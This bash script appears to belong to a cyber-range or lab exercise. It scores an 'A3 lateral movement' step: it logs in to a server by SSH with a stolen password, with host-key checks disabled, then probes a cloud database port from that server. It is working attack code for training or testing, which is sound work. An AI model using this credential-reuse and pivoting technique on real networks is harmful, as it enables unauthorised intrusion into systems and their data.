#!/usr/bin/env bash
# A3 lateral movement. From Kali, log in to the local server with the stolen password,
# then from there reach the cloud database port. Prints how many machines were reached (0-2).
set -eu; . /tmp/.lab
mkdir -p ~/.ssh; ssh-keyscan -T5 10.10.20.10 >> ~/.ssh/known_hosts 2>/dev/null || true
reached=0
out=$(sshpass -e ssh -o StrictHostKeyChecking=no -o PreferredAuthentications=password -o PubkeyAuthentication=no -o ConnectTimeout=8 amina@10.10.20.10 \
      'echo HOP-SERVER; timeout 6 bash -c "exec 3<>/dev/tcp/10.20.2.10/5432" && echo REACHED-CLOUD-DB' 2>/dev/null)
grep -q HOP-SERVER <<<"$out" && reached=$((reached+1))
grep -q REACHED-CLOUD-DB <<<"$out" && reached=$((reached+1))
echo "$reached"
